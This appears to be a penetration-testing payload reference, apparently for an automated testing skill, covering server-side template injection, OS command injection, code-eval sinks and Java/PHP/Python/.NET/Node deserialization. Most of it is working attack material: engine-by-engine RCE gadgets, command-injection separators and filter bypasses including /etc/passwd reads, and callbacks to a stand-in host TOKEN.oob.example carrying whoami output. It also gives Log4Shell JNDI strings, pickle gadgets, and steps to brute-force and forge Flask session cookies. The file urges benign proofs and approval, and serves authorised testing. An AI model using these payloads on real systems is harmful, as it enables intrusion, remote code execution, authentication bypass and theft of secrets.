# Injection detection + benign-proof payloads (shared by ssti / command-injection / deserialization)
# Confirm with BENIGN proofs (arithmetic, sleep, OOB). NO destructive RCE. Approval-gated for exec.

## SSTI — engine detection via math, then identify
```
{{7*7}}  ${7*7}  #{7*7}  <%= 7*7 %>  ${{7*7}}  @(7*7)  #{7*7}
```
49 (or a template error) = template-evaluated. Then fingerprint:
```
{{7*'7'}}        -> 7777777 = Jinja2/Twig (python/php) ; 49 only = Java (freemarker/velocity)
${7*7}           -> Freemarker/Velocity/Spring EL
#{7*7}           -> Ruby ERB-ish / JSF EL
```
Benign engine-specific proof (NOT RCE): e.g. Jinja2 `{{ config }}`; confirm sandbox vs escape before any exec.

## Command injection — benign confirmation
```
;id            |id            `id`           $(id)          %0aid
; sleep 5      && ping -c1 OOB    | curl http://OOB/
# blind: OOB (DNS/HTTP to collaborator) or timing (sleep). PREFER OOB/sleep over `id` output.
```

## Deserialization — markers + OOB
```
Java:   rO0AB...        (base64 of \xac\xed\x00\x05 serialized header)  — ysoserial gadgets (URLDNS for benign OOB)
PHP:    O:4:"User":...   (serialized object) ; __wakeup/__destruct gadgets
Python: pickle opcodes (c__builtin__\neval...) — DANGEROUS, use a BENIGN OOB gadget only
.NET:   TypeConfuseDelegate / ViewState (__VIEWSTATE) ; ysoserial.net
Node:   __proto__ / serialized function (node-serialize) — OOB marker
```
Confirm deserialization benignly: a **URLDNS-style** gadget that only triggers a DNS/HTTP callback
(no code exec) proves the sink deserializes attacker data. Escalate to a real gadget ONLY with approval.

## OOB
Embed a unique `TOKEN.oob.example` so blind exec/deserialization is attributable. Confirm execution by
the callback (JS/command output or DNS), never by running destructive commands.

---
## SSTI — engine-specific RCE (extended)

### SSTI → RCE by engine (benign proof FIRST: `id` / OOB, not a shell)
```
# Jinja2 (Python) — globals walk to os:
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
#   filter-restricted env: build the command without quotes/spaces via request(), or stage a benign
#   base64 payload:  echo <base64>|base64 -d|bash   (reference pattern — use an OOB/`id` proof here)
# Twig (PHP):   {{['id']|filter('system')}}        {{['id']|map('system')|join}}
# Smarty (PHP): {system('id')}      {php}system('id');{/php}   {Smarty_Internal_Write_File::writeFile(...)}
# Freemarker:   <#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
# Velocity:     #set($e=$x.class.forName('java.lang.Runtime')...) (engine-specific gadget)
# Pug/Jade (Node): #{global.process.mainModule.require('child_process').execSync('id')}
# ERB (Ruby):   <%= `id` %>        <%= system('id') %>
```
Tool: `SSTImap -u '<url>' ...` (confirm manually; keep proofs benign). Chain confirmed RCE to the
`command-injection` verifier criteria (OOB/timing, no destructive command).

---
## Extended arsenal — SSTI fingerprint decision matrix

Fire one polyglot, read which delimiter evaluated, then confirm the engine. An error that quotes a
template-engine class name is itself a fingerprint (e.g. `freemarker.`, `jinja2.`, `twig.`, `OgnlException`).
```
# One-shot polyglot (all delimiters at once — a 49 / 7777777 / error narrows the engine):
${7*7}${{7*7}}{{7*7}}<%=7*7%>#{7*7}@(7*7){7*7}[[${7*7}]]#set($x=7*7)$x
```
| probe | result | candidate engine(s) | language |
|---|---|---|---|
| `{{7*7}}` | 49 | Jinja2, Twig, Nunjucks, Pebble, Tornado | Py / PHP / Node / Java |
| `{{7*'7'}}` | 7777777 | Jinja2, Tornado | Python |
| `{{7*'7'}}` | 49 | Twig | PHP |
| `{{7*7}}` | EMPTY (nothing rendered) | Django DTL (no arithmetic), Mustache, Handlebars, Go | Py / Node / Go |
| `{{ 6\|add:7 }}` | 13 | Django DTL — the `\|filter:arg` colon syntax is the DTL signature | Python |
| `{% if 1 %}X{% endif %}` | X | Django DTL (tag block evaluated) | Python |
| `{% csrf_token %}` | hidden `<input>` (errors in Jinja2) | Django DTL | Python |
| `${7*7}` | 49 | Freemarker, Spring-EL, Thymeleaf, Mako, JSP-EL | Java / Python |
| `#{7*7}` | 49 | Slim, JSF-EL, Pug (interp) | Ruby / Java / Node |
| `<%= 7*7 %>` | 49 | ERB, EJS | Ruby / Node |
| `{7*7}` | 49 | Smarty | PHP |
| `@(7*7)` | 49 | Razor | .NET |
| `[[${7*7}]]` | 49 | Thymeleaf | Java |
| `#set($x=7*7)$x` | 49 | Velocity | Java |
| `{{.}}` dumps context, math inert | — | Go text/template, Mustache, Handlebars | Go / Node |

**Critical un-blinding (don't drop the lead):** `{{7*7}}` rendering EMPTY is NOT "not SSTI" — Django DTL has
no arithmetic, so a `{{7*7}}→49` oracle SILENTLY DROPS real DTL injection. If `{{7*7}}` is inert but
`{{ 6|add:7 }}`→`13` or `{% if 1 %}X{% endif %}`→`X`, the expression WAS evaluated ⇒ Django DTL. Jinja2
differential: `{{7*'7'}}`→`7777777` ⇒ Jinja2/Python semantics → route to the Jinja2 `__subclasses__`→`os.popen`
ladder; `{{7*7}}` empty + `{{ 6|add:7 }}`→13 ⇒ DTL → route to the DTL escalation ladder below. (Caveat: Django
can be wired to a Jinja2 backend, so `7777777` proves the ENGINE, not the framework.)

---
## Extended arsenal — SSTI benign eval proof + context read, by engine

Primary proof is pure arithmetic/string (truly benign, can't be confused with reflection). The context
object is read-only info-disclosure — useful but may leak secrets, so REDACT. RCE gadgets are separate below.
| engine (lang) | benign eval proof | benign context read (info-disclosure — redact) |
|---|---|---|
| Jinja2 (Py) | `{{7*7}}` / `{{7*'7'}}` | `{{ self }}` `{{ request }}` `{{ config }}` |
| Mako (Py) | `${7*7}` | `${ self.module }` `${ dir() }` |
| Tornado (Py) | `{{7*7}}` | `{{ handler }}` `{{ locale }}` |
| Twig (PHP) | `{{7*7}}` | `{{ _self }}` `{{ _context }}` `{{ dump() }}` |
| Smarty (PHP) | `{7*7}` | `{$smarty.version}` `{$smarty.server}` |
| Freemarker (Java) | `${7*7}` | `${.data_model}` `${.globals}` |
| Velocity (Java) | `#set($x=7*7)$x` | `$class` `$application` |
| Spring-EL (Java) | `${7*7}` / `#{7*7}` | `#{systemProperties}` `#{T(java.lang.System)}` |
| Thymeleaf (Java) | `[[${7*7}]]` | `[[${#request}]]` `[[${#ctx}]]` |
| Pebble (Java) | `{{7*7}}` | `{{ request }}` |
| ERB (Ruby) | `<%= 7*7 %>` | `<%= self %>` `<%= ENV %>` |
| Slim (Ruby) | `#{7*7}` | `#{ENV}` |
| Liquid (Ruby) | `times` filter math (sandboxed) | `{{ settings }}` — usually info-leak only |
| EJS (Node) | `<%= 7*7 %>` | `<%= Object.keys(this) %>` |
| Nunjucks (Node) | `{{7*7}}` | `{{ self }}` |
| Handlebars (Node) | `{{this}}` (no math) | `{{this}}` |
| Pug/Jade (Node) | `#{7*7}` | `#{Object.keys(global)}` |
| Razor (.NET) | `@(7*7)` | `@Context` `@Html` |
| Go text/template | `{{.}}` (math inert) | `{{ . }}` `{{ printf "%+v" . }}` |

Engine-specific RCE gadgets for engines NOT already covered up top (approval-gated; prove 7*7 / `id` / OOB FIRST):
```
# --- Python ---
# Mako:
<%import os%>${os.popen('id').read()}            ${__import__('os').popen('id').read()}
# Tornado:
{% import os %}{{ os.popen('id').read() }}
# --- Java / Spring ---
# Thymeleaf (inline + preprocessing fragment forms):
[[${T(java.lang.Runtime).getRuntime().exec('id')}]]
__${T(java.lang.Runtime).getRuntime().exec('id')}__::.x
# Spring-EL (SpEL):
T(java.lang.Runtime).getRuntime().exec('id')     new java.lang.ProcessBuilder({'id'}).start()
# Velocity (classic reflection gadget):
#set($e="e")$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("id")
# Pebble (method-reflection off a literal, newer versions):
{% set rt=(1).getClass().forName('java.lang.Runtime') %}... getRuntime().exec('id')
# --- Ruby ---
# Slim / Erubi:   #{ `id` }      #{ system('id') }
# Liquid:         sandboxed by default -> usually info-leak only; audit registered filters/tags
# --- Node ---
# EJS:        <%- global.process.mainModule.require('child_process').execSync('id') %>
# Nunjucks:   {{range.constructor("return global.process.mainModule.require('child_process').execSync('id')")()}}
# Handlebars: prototype/helper gadget resolving require('child_process').execSync('id')  (version-specific)
# --- .NET ---
# Razor:      @{ System.Diagnostics.Process.Start("cmd.exe","/c whoami"); }
# --- Go ---
# text/template: no arithmetic. Impact = calling a dangerous METHOD exposed on the data object, else info-leak:
{{ .SomeExposedMethod "id" }}        {{ . }}        # html/template auto-escapes OUTPUT (not a sink guard)
```

---
## Extended arsenal — SSTI sandbox + filter bypass (keep to 7*7 / id / OOB)

Jinja2-centric but the ideas (attribute walk, quote-free, space-free, name-from-request) generalize.
```
# Attribute access when '.' or '[]' is filtered:
{{ ''|attr('__class__') }}                               # |attr instead of .__class__
{{ self.__init__.__globals__ }}                           # reach module globals
{{ ''.__class__.__mro__[1].__subclasses__() }}            # walk subclasses to locate os/subprocess (benign enum)
{{ request.application.__globals__.__builtins__.__import__('os').popen('id').read() }}
# No quotes (pull strings from the request, build chars):
{{ request.args.c }}                                      # command comes from a request arg -> no quotes in template
{{ ()|attr(request.args.a) }}                             # attribute NAME from a request arg
{{ dict(a=1)|join }}                                      # emit chars/strings without quote literals
# No spaces: concatenate with ~, use %0a / + , or push args through request params
{{''|attr(request.args.x)}}
# Blacklist on _ / class / mro: use |attr, hex \x5f for '_', unicode escapes, or request-sourced names
# Whatever the bypass, the BENIGN proof stays the same: resolve to `id` output or an OOB nslookup/curl to TOKEN.oob.example
```

---
## Extended arsenal — Django DTL (Django Template Language) un-blinding + escalation

DTL ≠ Jinja2. It is sandboxed-by-design: names starting `_` are blocked, `alters_data` methods are never
called, and you cannot call a method WITH arguments. So **plain DTL SSTI is usually INFO-DISCLOSURE**, not
RCE — report it as such and don't over-claim.

### Fingerprint (fire these when `{{7*7}}` is inert but the field is reflected)
```
{{ 6|add:7 }}            -> 13      # |filter:arg colon syntax = the DTL signature (DTL has no arithmetic operator)
{% if 1 %}X{% endif %}   -> X       # tag block evaluated
{% csrf_token %}         -> <input type="hidden" name="csrfmiddlewaretoken" ...>   (raises in Jinja2)
{% debug %}              -> dumps context + loaded modules (big info-disclosure tell)
```

### Baseline yield = info-disclosure (benign; redact secrets)
```
{{ settings }}            {{ settings.SECRET_KEY }}      # SECRET_KEY leak -> secrets + deserialization (session forge)
{{ request }}             {{ request.META }}             {{ request.user }}
{{ csrf_token }}          {% debug %}                    # context + model objects + DB settings
```
A readable `SECRET_KEY` here is the pivot into the signed-session forge below (a two-sink chain, not self-contained RCE).

### DTL → RCE escalation ladder (the go/no-go test)
DTL still (a) auto-invokes ZERO-ARG methods during `a.b.c` attribute resolution and (b) allows any PUBLIC
(non-`_`) attribute. The RCE bridge is reaching `sys.modules` through a PUBLIC-attribute chain from a context
object — the `_`-block never fires because the frame globals are reachable via public names:
```
# canonical public-attribute chain from a context object that exposes a pathlib.Path:
{{ some_path.iterdir }}                                  # Django CALLS the zero-arg method -> a generator object
{{ some_path.iterdir.gi_frame.f_globals }}              # gi_frame (public) -> f_globals (public) = the module globals
{{ some_path.iterdir.gi_frame.f_globals.sys.modules }}  # every loaded module: os / subprocess / the DB client / gc
# from sys.modules reach os / subprocess / the app's DB client -> a command or secondary sink
```
**Go/no-go:** *reachability of `sys.modules` via a public (non-`_`) chain from any context object is the
"DTL-SSTI-is-actually-RCE" test.* No such public chain ⇒ the finding stays info-disclosure.

### Custom tag/filter = the usual escape hatch
An app-registered tag/filter that RE-RENDERS one of its parameters as a template (unescaped, full context)
collapses DTL's sandbox AND its output-escaping — info-disclosure becomes full injection. Add a probe/detection
step for app re-render tags (e.g. an `{% include %}`-style tag taking an attacker-controlled template name/string).

### Two-sink note (don't score DTL SSTI as self-contained RCE)
DTL RCE is usually a TWO-SINK chain: the template read only reaches a credential/secondary sink; the actual
code-exec is a SEPARATE sink (`eval()` / `pickle` / `yaml.load`) fed by storage the SSTI-gained access can now
write. Model "DTL SSTI -> stolen credential / 2nd sink -> RCE", not SSTI-as-RCE.

### Benign proof (evaluation vs execution)
Distinguish *evaluation* (`{{ 6|add:7 }}`→`13`) from *execution* (a module/command actually reached). Keep it
in-band and self-cleaning where feasible (e.g. a test record that returns `uid/gid/pid/hostname` then
self-deletes). Detection ref: semgrep `python.django.security.globals-as-template-context`.

---
## Extended arsenal — OS command injection: separators, substitution, context (sh/bash)

Benign confirmation only — `id`/`whoami`, `sleep` timing, or an OOB DNS/HTTP canary. No shells, no C2.
```
# Inline separators (append to a command the app already runs):
;   &   &&   ||   |   %0a(newline)   %0d   $'\n'
# Command substitution (when input lands INSIDE a command string):
$(id)    `id`    <(id)    >(id)
# Context breakouts (match the quoting around the injection point):
value; id                         # statement terminator
value | id                        # pipe stdout into id
value || id                       # runs only if the first command fails
value && id                       # runs only if the first command succeeds
"value"; id ; echo "              # break out of a double-quoted argument
'value'; id ; echo '              # break out of a single-quoted argument
val%0aid                          # newline injection — extremely common in web params
```
Benign confirmation (choose by egress + noise):
```
; id                              # identity (benign, direct output)
; sleep 5                         # time-based — compare against a 0s baseline
; curl http://TOKEN.oob.example/$(whoami)      # OOB HTTP, marker = whoami (benign)
; nslookup $(whoami).TOKEN.oob.example         # OOB DNS — survives HTTP egress filtering
` ping -c1 TOKEN.oob.example `                  # resolution-triggered DNS lookup
; id > /var/www/html/rs_<rand>.txt              # output REDIRECTION: write to a web-served dir, then GET it
; whoami > static/rs_<rand>.txt                 # try candidate webroots: /var/www/html, ./static, ./public, ./uploads
```
| technique | payload | proof |
|---|---|---|
| sleep | `; sleep 5` | response delayed ~5s vs baseline |
| conditional | `; [ $(id -u) = 0 ] && sleep 5` | boolean fact encoded as a delay |
| OOB DNS | `; nslookup x.TOKEN.oob.example` | DNS hit logged at the collaborator |
| OOB HTTP | `; curl http://TOKEN.oob.example/x` | HTTP hit (method/UA/exfil marker) |
| output-redirection | `; id > <webroot>/rs_<rand>.txt` then `GET /rs_<rand>.txt` | the command output is retrieved over HTTP — the channel for when there is NO direct output AND NO outbound egress, but a writable dir is web-served (ladder rung `output-redirection`) |

---
## Extended arsenal — command injection: argument & filter bypass (bash)
```
# Spaces filtered -> IFS / brace expansion / redirection / tab:
cat</etc/passwd                        # input redirection instead of a space
{cat,/etc/passwd}                      # brace expansion splits args
cat$IFS/etc/passwd                     # $IFS is a space/tab by default
cat$IFS$9/etc/passwd                   # $9 expands to empty, leaving a clean separator
# Slashes filtered -> build "/" from an env var:
echo ${PATH:0:1}                       # first char of PATH == "/"
# Keyword blacklist (id/cat/...) -> quote/escape/concat/glob insertion keeps the exec'd token intact:
w'h'oami    wh\oami    who$@ami    who''ami    $'\x69\x64'      # the last builds "id" from hex
/???/??t  /???/p??s??                  # globbing resolves to /bin/cat  /etc/passwd
a=i;b=d;$a$b                           # assemble "id" from pieces (no literal "id")
# No-exec staging (benign ONLY): the decoded command MUST stay benign (id/whoami), NEVER a shell/reverse shell:
echo aWQK|base64 -d|sh                 # aWQK -> "id"  (reference pattern; keep the payload benign)
# HTTP-layer encoding: url-encode ; & | %0a; double-encode if a WAF strips one layer
```

---
## Extended arsenal — Windows command injection (cmd.exe + PowerShell)
```
# cmd.exe separators:
value & whoami            value && whoami            value | whoami            value || whoami
# cmd substitution-ish (capture output via FOR):
value & for /f %i in ('whoami') do @echo %i
# env-var tricks (obfuscation / char building):
%COMSPEC%                             # resolves to the cmd path
%HOMEPATH:~0,1%                       # slice an env var to build individual chars
# PowerShell:
value; whoami                         value | whoami                         $(whoami)        # subexpression
# PowerShell benign timing / OOB:
; Start-Sleep 5                       # time-based
; Resolve-DnsName x.TOKEN.oob.example # OOB DNS
; nslookup x.TOKEN.oob.example
# Encoded form (obfuscation): powershell -enc <base64-UTF16LE>  -- decoded command MUST stay benign (whoami/sleep)
# Blind timing on Windows: & timeout /t 5   (cmd)   ;Start-Sleep 5 (PS)
```

---
## Extended arsenal — code-injection / eval sinks by language

Each language: the sinks, a benign eval proof, and a DNS/HTTP OOB that proves execution WITHOUT a shell.
```
# ===== PHP =====
# Sinks: eval()  assert()  preg_replace('/x/e',...)  create_function()  call_user_func()
#        system/exec/shell_exec/passthru/popen/proc_open/backticks  include/require(+ data://)
# Benign eval proof:  print(7*7);  -> 49     |  var_dump(7*7)     |  md5(42)
# assert (string arg is eval'd in older PHP):   x' and print(7*7) and '1
# preg_replace /e (deprecated but still seen):  pattern /.*/e  replacement  print(7*7)
# OOB (no shell):  file_get_contents('http://TOKEN.oob.example/'.urlencode(php_uname()));
# include bridge:  ?page=data://text/plain;base64,<b64 of  <?=7*7;?> >      (LFI -> eval)

# ===== Python =====
# Sinks: eval() exec() compile() __import__  str.format/f-string on attacker format  input()(py2)
#        subprocess.*  os.system  pickle.loads  yaml.load(Loader=)/unsafe_load  template render
# Benign proof:  7*7   |   __import__('socket').gethostbyname('TOKEN.oob.example')   # OOB DNS, no shell
# format-string sink (no eval needed):  {0.__class__}  /  {ENV[SECRET]}   -> info-disclosure
# yaml:  !!python/object/apply:socket.gethostbyname ['TOKEN.oob.example']   # DNS-only benign
#        !!python/object/apply:os.system ['id']                             # APPROVAL-GATED

# ===== Node.js =====
# Sinks: eval()  Function()  vm / vm2 (sandbox escape)  child_process.exec/execSync/spawn  require()  setTimeout("str")
# Benign proof:  7*7   |   require('dns').lookup('TOKEN.oob.example',()=>{})     # OOB DNS, no shell
# Function ctor:  Function('return 7*7')()
# vm2 escapes are version-specific (APPROVAL-GATED) -> prove the breach with an OOB DNS only

# ===== Ruby =====
# Sinks: eval/instance_eval/class_eval  send/public_send  system/%x[]/`...`  open('|cmd')  ERB.new(x).result
# Benign proof:  7*7   |   require('resolv'); Resolv.getaddress('TOKEN.oob.example')   # OOB DNS
# open('|id')  and  `id`  are RCE -> APPROVAL-GATED

# ===== Java expression languages =====
# EL (JSP/JSF ${...}):   ${7*7}   ${pageContext}   ${''.getClass().forName('java.lang.Runtime')...}   (appr.-gated)
# OGNL (Struts2 %{...}): %{7*7}   then (memberAccess sandbox bypass) @java.lang.Runtime@getRuntime().exec('id') (appr.-gated)
# SpEL (#{...}/${...}):  T(java.lang.Math).random()   |   T(java.lang.Runtime).getRuntime().exec('id')  (appr.-gated)
# MVEL / JEXL / Groovy(GString):  7*7   ;   "id".execute()  (Groovy, APPROVAL-GATED)
```

---
## Extended arsenal — Java deserialization (benign URLDNS / DNS-only proof FIRST)
```
# Detection markers (any encoding of the stream header bytes AC ED 00 05):
rO0AB...            # base64 of the serialized header
aced0005...         # hex
H4sIA...            # gzip-then-base64 (compressed stream)
Content-Type: application/x-java-serialized-object
# Common carriers: cookies, hidden fields, JSF __VIEWSTATE (javax.faces.ViewState), RMI/JMX, JMS, AMF,
#                  WebLogic T3, Spring HTTP invoker, and Jackson/XStream/Kryo endpoints.
```
Benign confirmation (preferred — no code execution):
```
# URLDNS: a HashMap gadget whose deserialization resolves a URL host via DNS. Pure lookup, zero code exec:
ysoserial URLDNS "http://TOKEN.oob.example/" | base64 -w0          # paste into the sink; DNS hit == vulnerable
# JRMPClient: opens a TCP connection to an attacker host (OOB TCP proof, still no local exec):
ysoserial JRMPClient "HOST:1099" | base64 -w0
```
RCE gadget families (APPROVAL-GATED; run URLDNS first, then stop unless approved). Availability depends on
classpath libraries — pick by the detected dependencies; names below are gadget techniques, not sources:
```
CommonsCollections1-7   CommonsBeanutils1   Spring1/2   Groovy1   Hibernate1/2   ROME   C3P0   Clojure   Jdk7u21
FileUpload1             # file-write only (less dangerous than exec) — still approval-gated
```
JNDI / LDAP injection (Log4Shell-class string sink):
```
${jndi:ldap://TOKEN.oob.example/x}       # proof = LDAP/DNS callback (benign)
${jndi:dns://TOKEN.oob.example/x}        # DNS-only variant
# Remote class-loading -> RCE is APPROVAL-GATED; the callback alone proves reachability.
# Obfuscations seen in the wild: ${${lower:j}ndi:...}   ${${::-j}${::-n}di:...}
# Tools: ysoserial, marshalsec (JNDI/LDAP referral server), gadgetinspector.
```

---
## Extended arsenal — PHP object injection / deserialization
```
# Detection markers:  O:4:"User":2:{...}   a:2:{...}   s:/i:/b: typed fields   base64 of the same in cookies/params
#   error noise: __PHP_Incomplete_Class, "unserialize()" warnings on malformed input.
# Magic methods that fire a POP chain: __wakeup  __destruct  __toString  __call  __get  __set  __invoke
# Benign proof that needs NO code exec: a gadget whose magic method performs an OOB HTTP/SSRF to the canary
#   (SoapClient / Guzzle / Monolog families) -> proves the blob was deserialized without running a shell:
O:10:"SoapClient":3:{...s:8:"location";s:30:"http://TOKEN.oob.example/x";...}    # SSRF-on-deserialize benign proof
# phar:// deserialization (object metadata is auto-unserialized by file ops on a phar):
#   sinks: file_exists / fopen / getimagesize / file_get_contents / is_file(..., 'phar://x.phar/f')
#   upload a benign .phar whose metadata object triggers the OOB/SSRF gadget above.
# Tool: phpggc -l (list chains); phpggc <chain> system id  (RCE chain = APPROVAL-GATED; OOB/SSRF first).
```

---
## Extended arsenal — Python pickle / PyYAML (DANGEROUS — benign OOB only)

`__reduce__` returns `(callable, args)` and is CALLED on load, before any app logic. The benign canary is a
DNS/HTTP lookup, never `os.system`, never a shell, no file/env access.
```
# Markers:  base64 starting gASV / gAR / gAN (proto 2-5)   \x80\x04 header   c__builtin__\neval   cos\nsystem
#           Content-Type application/python-pickle ; .pkl/.joblib model files (torch.load unpickles too)
class P:
    def __reduce__(self):
        import socket
        return (socket.gethostbyname, ("TOKEN.oob.example",))   # OOB DNS proves execution — no shell / no C2
# pickle.dumps(P()) -> feed the sink; a DNS hit at the collaborator == arbitrary-code sink confirmed (benign).
# PyYAML (yaml.load without SafeLoader / unsafe_load):
!!python/object/apply:socket.gethostbyname ['TOKEN.oob.example']    # benign DNS proof
!!python/object/apply:os.system ['id']                             # APPROVAL-GATED
# jsonpickle / dill / numpy allow_pickle=True share the reduce semantics -> same benign DNS proof.
# Audit without loading: fickling / picklescan flag the REDUCE / GLOBAL opcodes (evidence without execution).
```

---
## Extended arsenal — Flask signed-session cookie carrier (forge → pickle sink)

The pickle `__reduce__` primitive above is the PAYLOAD; this is the CARRIER + the key-recovery around it.
Flask's `session=` cookie is **signed, not encrypted** — decode every segment with NO key, and remember a
forged cookie is only RCE against a concrete pickle sink (never the default JSON serializer).

### Fingerprint the cookie
```
# Cookie named `session`, value = three base64url segments:   <payload>.<timestamp>.<hmac>
# A leading '.' = zlib-compressed payload.  Payload decodes to JSON via itsdangerous TaggedJSONSerializer
#   tags: {" b": "..."} (bytes)   " t" (tuple)   " d" (datetime).   Werkzeug/gunicorn + Jinja error pages corroborate.
eyJ1c2VyIjoi... . Zx... . 3mL...        # base64url(JSON) . base64url(timestamp) . base64url(HMAC)
.eJx... . Zx... . 3mL...                # leading dot = zlib-compressed payload
```

### Decode-every-signed-token reflex (signed ≠ encrypted)
```
flask-unsign --decode --cookie '<session cookie>'       # no key needed — read the plaintext NOW
```
Flag secrets / internal-state / serialized blobs in the plaintext. **An oversized `session=` cookie (>512 B,
hard-flag >1 KB) = server state serialized client-side** = first-class recon signal (often secrets or
serialized objects) → route to auth-context / secrets.

### Serializer distinction (prevents a FALSE RCE claim)
Flask's DEFAULT serializer is JSON (`TaggedJSONSerializer`) → forging a default cookie = **AUTH BYPASS /
identity-flip, NOT RCE.** Pickle-RCE requires a concrete pickle sink consuming session data: app code calling
`pickle.loads` / `jsonpickle` / `yaml.load` (e.g. OAuth-flow persistence), or a pickling extension
(Flask-Caching ≤ 1.10.1, Flask-Session with `SESSION_USE_SIGNER=False` / filesystem store, a custom
`SESSION_SERIALIZER`). Only THEN does a forged cookie carrying a pickle `__reduce__` gadget reach RCE.

### SECRET_KEY recovery (ordered by likelihood)
```
# 1. leaked/reused — key inside the cookie payload itself, JS bundles, API responses, error pages, debug echo
# 2. public/source — /.git/, app.py / config.py / settings.py, Dockerfile, CI logs, .env
# 3. debug mode    — Werkzeug interactive debugger (/console, PIN) / tracebacks
# 4. default/weak  — dev / secret / changeme / tutorial keys
# 5. brute         — flask-unsign --unsign against rockyou / flask-unsign-wordlist   (HMAC, offline, fast)
flask-unsign --unsign --cookie '<session cookie>' --wordlist rockyou.txt
```

### Secret-reuse check (the pivot)
Test each embedded high-entropy value *in* the decoded payload AS the HMAC signing key (sign a test cookie) —
a value the cookie CARRIES that also SIGNS it = forgeable. "Decode every signed token" is the reflex.

### Forge (once the key is known)
```
flask-unsign --sign --cookie "{'user':'admin'}" --secret '<key>'    # auth-bypass forge (default JSON serializer)
# or itsdangerous: URLSafeTimedSerializer(secret).dumps({...})
# RCE forge ONLY against a confirmed pickle sink: carry a pickle __reduce__ gadget (see the pickle block above).
```
Benign proof for the pickle path: a `__reduce__` returning `time.sleep(N)` → latency tracks N (preferred, zero
egress) + control tests; the existing `socket.gethostbyname("TOKEN.oob.example")` DNS gadget is the OOB
fallback. Never a shell / destructive command. Deep forge → pickle exploitation lives in `deserialization`.

---
## Extended arsenal — .NET deserialization
```
# Markers:  AAEAAAD/////  (BinaryFormatter base64)   __VIEWSTATE=...   "$type": in JSON (Json.NET)
#           TypeNameHandling   SimpleTypeResolver   System.RuntimeType
# Dangerous formatters / configs:
#   BinaryFormatter, LosFormatter / ObjectStateFormatter (ViewState), SoapFormatter, NetDataContractSerializer,
#   Json.NET TypeNameHandling=Auto/All/Objects, JavaScriptSerializer + SimpleTypeResolver, typed XmlSerializer,
#   DataContractSerializer (known-types), FastJSON, fsPickler.
# ViewState: if __VIEWSTATE lacks a MAC (enableViewStateMac=false) or the machineKey is known -> deserialization.
#   Decode first (viewgen / ysoserial.net --generator) ; a real gadget is APPROVAL-GATED.
# Gadgets (ysoserial.net): TypeConfuseDelegate, ActivitySurrogateSelector, ObjectDataProvider, WindowsIdentity,
#   DataSet, RolePrincipal -- all RCE -> APPROVAL-GATED.
# Benign-first proof: a parse differential / forced type-load error showing the resolver honored an
#   attacker-supplied $type, or an OOB via a URI-typed property -- no gadget executed.
```

---
## Extended arsenal — Node.js / Ruby / other deserialization
```
# ===== Node =====
# node-serialize: a function property containing an IIFE runs on unserialize():
```
```json
{"x":"_$$ND_FUNC$$_function(){require('dns').lookup('TOKEN.oob.example',()=>{})}()"}
```
```
#   benign OOB DNS above; the child_process form is APPROVAL-GATED. Markers: _$$ND_FUNC$$_ , $$ND_FUNC$$
# funcster / serialize-to-js / cryo -- similar function-revival sinks; same benign DNS proof.

# ===== Ruby =====
# Marshal.load  (marker \x04\x08 ; base64 BAg...)   |   YAML.load/Psych  !ruby/object:...   |   Oj.load
# Universal gadget chains exist (technique names only); prove benignly, escalate only with approval.

# ===== Generic deserializer rule =====
# For ANY deserializer: prefer a gadget whose ONLY effect is a DNS/HTTP hit to TOKEN.oob.example.
# A callback proves the attacker-controlled blob was deserialized WITHOUT executing code locally.
```

---
## Extended arsenal — benign-proof & OOB canary cheatsheet (all three classes)

| class | sink seen | first benign proof (no RCE) | escalation (approval-gated) |
|---|---|---|---|
| SSTI | `{{7*7}}` -> 49 | arithmetic / string eval | engine RCE gadget -> `id` / OOB |
| SSTI (Django DTL) | `{{7*7}}` EMPTY but `{{6\|add:7}}`->13 | filter-eval (`6\|add:7`->13) | `sys.modules` via public `gi_frame` chain / custom re-render tag / 2nd sink |
| cmd-injection | metachar reflected | `sleep` timing / OOB DNS | `id` / `whoami`, no shell |
| code eval | eval/exec parameter | `7*7` / OOB DNS lookup | language RCE -> `id` / OOB |
| Java deser | `rO0AB` / ViewState | URLDNS DNS callback | gadget chain (classpath-dependent) |
| PHP deser | `O:` / phar | SoapClient SSRF -> OOB | phpggc chain |
| Python pickle | `gASV` / `.pkl` | `__reduce__` -> socket DNS | `os.system` reduce |
| Flask signed session | `session=` 3 b64url segs | `flask-unsign --decode` (no key) | recover SECRET_KEY -> forge -> pickle sink (JSON default = auth-bypass only) |
| .NET deser | `AAEAAAD` / `$type` | type-resolver differential | ysoserial.net gadget |
| Node deser | `_$$ND_FUNC$$_` | DNS-lookup IIFE | child_process IIFE |

OOB canary construction (attributable per injection point so blind hits map back to a sink):
```
TOKEN=$(openssl rand -hex 4)                       # e.g. 1a2b3c4d -- unique per sink
#  DNS:   ${TOKEN}.oob.example              (survives HTTP egress filtering; read at the authoritative DNS log)
#  HTTP:  http://TOKEN.oob.example/${TOKEN} (richer: captures method / UA / exfil-as-proof)
# Collaborator-style servers (interactsh and the like) capture DNS+HTTP+SMTP; confirm by the TOKEN, not a guess.
# Timing baseline: measure N clean requests, then inject sleep 5 / Start-Sleep 5 ; a clean >4s delta is the proof.
```
```
# Tools (confirm MANUALLY, keep proofs benign): SSTImap, tplmap (SSTI); commix (cmd-injection);
#   ysoserial + marshalsec (Java); ysoserial.net + viewgen (.NET); phpggc (PHP); fickling + picklescan (pickle audit).
```

---
## Extended arsenal — Java gadget-family -> required library (selection table)

URLDNS / JRMPClient prove the sink deserializes (above) with NO gadget library. An RCE gadget only fires if
its backing library is on the target classpath — pick by detected deps, don't spray. (`GadgetProbe` leaks which
classes resolve; grep deps for `*commons*collections*`, `InvokeTransformer`, spring/groovy/rome jars.)
| ysoserial family | required classpath library | effect / note | feasibility |
|---|---|---|---|
| URLDNS | none (pure JDK) | DNS lookup only | detection — always try first |
| JRMPClient / JRMPListener | none (pure JDK RMI) | OOB TCP / RMI connect-back | detection / relay |
| Jdk7u21 | none (JDK <= 7u21) | RCE, no 3rd-party lib | runtime-version-gated |
| CommonsCollections1,3,5,6,7 | commons-collections 3.1 | RCE (InvokeTransformer) | lib-gated (CC6/7 JDK-version-agnostic) |
| CommonsCollections2,4 | commons-collections4 4.0 | RCE | lib-gated |
| CommonsBeanutils1 | commons-beanutils (+collections,+logging) | RCE | lib-gated |
| Spring1 / Spring2 | spring-core+spring-beans / +spring-aop | RCE | lib-gated |
| Groovy1 | groovy 1.7–2.4.3 | RCE | lib+version-gated |
